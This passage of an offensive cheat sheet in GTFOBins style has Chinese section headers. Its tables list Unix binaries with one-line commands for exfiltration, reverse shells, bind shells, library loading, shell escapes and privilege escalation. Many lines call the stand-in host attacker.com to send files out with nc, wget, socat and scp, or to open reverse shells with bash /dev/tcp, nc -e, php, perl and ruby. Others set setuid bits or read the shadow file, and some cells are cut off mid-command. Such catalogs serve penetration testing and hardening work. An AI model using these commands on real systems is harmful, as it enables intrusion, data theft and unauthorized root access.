| `kubectl` | `kubectl proxy --address=0.0.0.0 --port=12345 --www=/path/to/dir/ --www-prefix=/x/` | - |
| `lp` | `lp /path/to/input-file -h attacker.com` | - |
| `lua` | `lua -e '` | - |
| `nc` | `nc -l -p 12345 </path/to/input-file` | - |
| `nc` | `nc attacker.com 12345 </path/to/input-file` | - |
| `nginx` | `cat >/path/to/temp-file <<EOF` | - |
| `node` | `node -e 'require("fs").createReadStream("/path/to/input-file").pipe(require("http").request("http://attacker.com/path/to/output-file"))'` | - |
| `openssl` | `openssl s_client -quiet -connect attacker.com:12345 </path/to/input-file` | - |
| `perl` | `perl -MIO::Socket::INET -e '$s = new IO::Socket::INET(PeerAddr=>"attacker.com", PeerPort=>80, Proto=>"tcp") or die;open(my $file, "<", "/path/to/input-file") or` | - |
| `php` | `php -S 0.0.0.0:80` | - |
| `python` | `python -c 'import sys` | - |
| `python` | `python -c 'import sys` | - |
| `restic` | `restic backup -r rest:http://attacker.com:12345/x /path/to/input-file` | - |
| `rlogin` | `rlogin -l DATA -p 12345 attacker.com` | - |
| `ruby` | `ruby -run -e httpd . -p 80` | - |
| `scp` | `scp /path/to/input-file user@attacker.com:/path/to/output-file` | - |
| `sftp` | `sftp user@attacker.com` | - |
| `smbclient` | `smbclient '\\attacker.com\share' -c 'put /path/to/input-file /path/to/output-file'` | - |
| `socat` | `socat -u file:/path/to/input-file tcp-connect:attacker.com:12345` | - |
| `ssh` | `echo DATA \| ssh user@attacker.com 'cat >/path/to/output-file"` | - |
| `sshfs` | `sshfs user@attacker.com:/ /path/to/dir/` | - |
| `tailscale` | `tailscale serve --http=12345 /path/to/input-file` | - |
| `tar` | `tar cvf user@attacker.com:/path/to/output-file /path/to/input-file --rsh-command=/bin/ssh` | - |
| `tftp` | `tftp attacker.com` | - |
| `wget` | `wget --post-file=/path/to/input-file http://attacker.com` | - |
| `wget` | `wget --post-data=DATA http://attacker.com` | - |
| `whois` | `whois -h attacker.com -p 12345 DATA` | - |
| `zsh` | `zsh -c 'zmodload zsh/net/tcp;ztcp attacker.com 12345;echo -n "$(</path/to/input-file)" >&$REPLY'` | - |

## reverse-shell（21）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `bash` | `bash -c 'exec bash -i &>/dev/tcp/attacker.com/12345 <&1'` | suid |
| `busybox` | `busybox nc -e /bin/sh attacker.com 12345` | - |
| `code` | `code tunnel --name xxxxxx` | - |
| `gawk` | `gawk 'BEGIN {` | suid |
| `go` | `echo -e 'package main\nimport (\n\t"os"\n\t"net"\n\t"syscall"\n)\n\nfunc main(){\n\tfd, _ := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM, 0)\n\tip := ne` | - |
| `jjs` | `jjs` | - |
| `jrunscript` | `jrunscript -e 'var host="attacker.com";` | - |
| `julia` | `julia -e 'using Sockets; sock=connect("attacker.com", parse(Int64, 12345)); while true; cmd = readline(sock); if !isempty(cmd); cmd = split(cmd); ioo = IOBuffer` | - |
| `lua` | `lua -e '` | suid |
| `nc` | `nc -e /bin/sh attacker.com 12345` | suid |
| `node` | `node -e 'sh = require("child_process").spawn("/bin/sh");` | suid |
| `openssl` | `mkfifo /path/to/temp-socket` | - |
| `perl` | `perl -e 'use Socket;$i="attacker.com";$p=12345;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S"` | - |
| `php` | `php -r '$sock=fsockopen("attacker.com",12345);exec("/bin/sh -i 0<&3 1>&3 2>&3");'` | suid |
| `python` | `python -c 'import sys,socket,os,pty;s=socket.socket()` | - |
| `ruby` | `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("attacker.com",12345);while(cmd=c.gets);IO.popen(cmd,"r"){\|io\|c.print io.read}end'` | - |
| `socat` | `socat tcp-connect:attacker.com:12345 exec:/bin/sh,pty,stderr,setsid,sigint,sane` | suid |
| `socket` | `socket -qvp '/bin/sh -i' attacker.com 12345` | suid |
| `tclsh` | `tclsh` | - |
| `telnet` | `mkfifo /path/to/temp-socket` | - |
| `zsh` | `zsh -c 'zmodload zsh/net/tcp;ztcp attacker.com 12345;zsh >&$REPLY 2>&$REPLY 0>&$REPLY'` | - |

## bind-shell（7）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `gawk` | `gawk 'BEGIN {` | suid |
| `go` | `echo -e 'package main\nimport (\n\t"os"\n\t"syscall"\n)\n\nfunc main(){\n\tfd, _ := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM, 0)\n\taddr := &syscall.` | - |
| `lua` | `lua -e '` | suid |
| `nc` | `nc -l -p 12345 -e /bin/sh` | suid |
| `node` | `node -e 'sh = require("child_process").spawn("/bin/sh");` | suid |
| `socat` | `socat tcp-listen:12345,reuseaddr,fork exec:/bin/sh,pty,stderr,setsid,sigint,sane` | suid |
| `socket` | `socket -svp '/bin/sh -i' 12345` | suid |

## library-load（11）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `bash` | `bash -c 'enable -f /path/to/lib.so x'` | suid |
| `curl` | `curl --engine /path/to/lib.so x` | - |
| `ffmpeg` | `ffmpeg -f lavfi -i anullsrc -af ladspa=file=/path/to/lib.so /path/to/temp-file.wav` | - |
| `ldconfig` | `echo /path/to/temp-dir/ >/path/to/temp-file` | - |
| `mysql` | `mysql --default-auth ../../../../../path/to/lib` | - |
| `nginx` | `cat >/path/to/temp-file <<EOF` | - |
| `openssl` | `openssl req -engine ./lib.so` | - |
| `python` | `python -c 'from ctypes import cdll; cdll.LoadLibrary("/path/to/lib.so")'` | capabilities |
| `ruby` | `ruby -e 'require "fiddle"; Fiddle.dlopen("/path/to/lib.so")'` | - |
| `ssh-keygen` | `ssh-keygen -D /path/to/lib.so` | - |
| `tclsh` | `tclsh` | - |

## inherit（80）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `apport-cli` | `apport-cli -f` | - |
| `apt-get` | `apt-get changelog apt` | - |
| `aptitude` | `aptitude changelog aptitude` | - |
| `aws` | `aws help` | - |
| `bashbug` | `bashbug` | - |
| `batcat` | `batcat --paging always /etc/hosts` | - |
| `bee` | `bee eval '...'` | - |
| `bundle` | `bundle help` | - |
| `bundle` | `touch Gemfile` | - |
| `busctl` | `busctl --show-machine` | - |
| `busybox` | `busybox ash` | - |
| `busybox` | `busybox cat` | - |
| `byebug` | `byebug --no-stop /path/to/script.rb` | - |
| `cargo` | `cargo help doc` | - |
| `cowsay` | `cowsay -f /path/to/script.pl x` | - |
| `cowthink` | `cowthink -f /path/to/script.pl x` | - |
| `cpan` | `cpan` | - |
| `crash` | `crash -h` | - |
| `crontab` | `crontab -e` | - |
| `dmesg` | `dmesg -H` | - |
| `dpkg` | `dpkg -l` | - |
| `dstat` | `dstat --xxx` | - |
| `easy_install` | `echo '...' >setup.py` | - |
| `eb` | `eb logs` | - |
| `ex` | `ex` | - |
| `exiftool` | `exiftool -if '...' /etc/passwd` | - |
| `facter` | `FACTERLIB=/path/to/dir/ facter` | - |
| `facter` | `facter --custom-dir=/path/to/dir/ x` | - |
| `gcloud` | `gcloud help` | - |
| `gdb` | `gdb -nx -ex 'python ...' -ex quit` | - |
| `gem` | `gem open debug` | - |
| `gem` | `gem build /path/to/script.rb` | - |
| `gem` | `gem install --file /path/to/script.rb` | - |
| `gimp` | `gimp -idf --batch-interpreter=python-fu-eval -b '...'` | - |
| `git` | `git help config` | - |
| `git` | `git branch --help config` | - |
| `irb` | `irb` | - |
| `journalctl` | `journalctl` | - |
| `knife` | `knife exec -E '...'` | - |
| `latexmk` | `latexmk -e '...'` | - |
| `less` | `less /etc/hosts` | - |
| `lualatex` | `lualatex -shell-escape '\directlua{...}\end'` | - |
| `luatex` | `luatex -shell-escape '\directlua{...}\end'` | - |
| `man` | `man man` | - |
| `msfconsole` | `msfconsole` | - |
| `needrestart` | `echo '...' >/path/to/temp-file` | - |
| `nmap` | `echo '...' >/path/to/temp-file` | - |
| `opencode` | `opencode db '...'` | - |
| `pandoc` | `echo '...' >/path/to/temp-file` | - |
| `pdb` | `echo '...' >/path/to/temp-file` | - |
| `pip` | `echo '...' >setup.py` | - |
| `pipx` | `echo '...' >/path/to/file.py` | - |
| `poetry` | `echo '...' >/path/to/temp-file` | - |
| `pry` | `pry` | - |
| `psql` | `psql` | - |
| `rake` | `rake -p '...'` | - |
| `rpm` | `rpm --eval '%{lua:...}'` | - |
| `rpmdb` | `rpmdb --eval '%{lua:...}'` | - |
| `rpmquery` | `rpmquery --eval '%{lua:...}'` | - |
| `rpmverify` | `rpmverify --eval '%{lua:...}'` | - |
| `run-mailcap` | `run-mailcap --action=view text/plain:/etc/hosts` | - |
| `run-mailcap` | `run-mailcap --action=edit text/plain:/path/to/output-file` | - |
| `rustc` | `rustc --explain E0001` | - |
| `sqlmap` | `sqlmap -u 127.0.0.1 --eval='...'` | - |
| `systemctl` | `systemctl` | - |
| `systemd-resolve` | `systemd-resolve --status` | - |
| `timedatectl` | `timedatectl list-timezones` | - |
| `tshark` | `echo '...' >/path/to/temp-file` | - |
| `vagrant` | `echo '...' >Vagrantfile` | - |
| `vigr` | `vigr` | - |
| `vim` | `vim -c ':py ...'` | - |
| `vim` | `vim -c ':lua ...'` | - |
| `vim` | `vim` | - |
| `vipw` | `vipw` | - |
| `volatility` | `volatility -f /path/to/core-dump volshell` | - |
| `wireshark` | `wireshark` | - |
| `wish` | `wish` | - |
| `yum` | `cat >/path/to/temp-dir/x<<EOF` | - |
| `zless` | `zless /path/to/input-file` | - |
| `zsh` | `zsh -c '</etc/hosts'` | - |

## privilege-escalation（15）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `chattr` | `chattr +i /path/to/input-file` | - |
| `chmod` | `chmod 6777 /path/to/input-file` | - |
| `chown` | `chown $(id -un):$(id -gn) /path/to/input-file` | - |
| `cp` | `cp /path/to/input-file /path/to/output-file` | - |
| `cp` | `cp --attributes-only --preserve=all /path/to/input-file /path/to/output-file` | - |
| `getent` | `getent shadow` | - |
| `install` | `install -m 6777 /path/to/input-file /path/to/output-dir/` | - |
| `ln` | `ln -fs /bin/sh /bin/ln` | - |
| `mount` | `mount -o bind /bin/sh /bin/mount` | - |
| `mv` | `mv /path/to/input-file /path/to/output-file` | - |
| `passwd` | `echo -e 'x\nx' \| passwd` | - |
| `setcap` | `setcap cap_setuid+ep /path/to/command` | - |
| `setfacl` | `setfacl -m u:$(id -un):rwx /path/to/input-file` | - |
| `unsquashfs` | `unsquashfs shell` | - |
| `unzip` | `unzip -K shell.zip` | - |
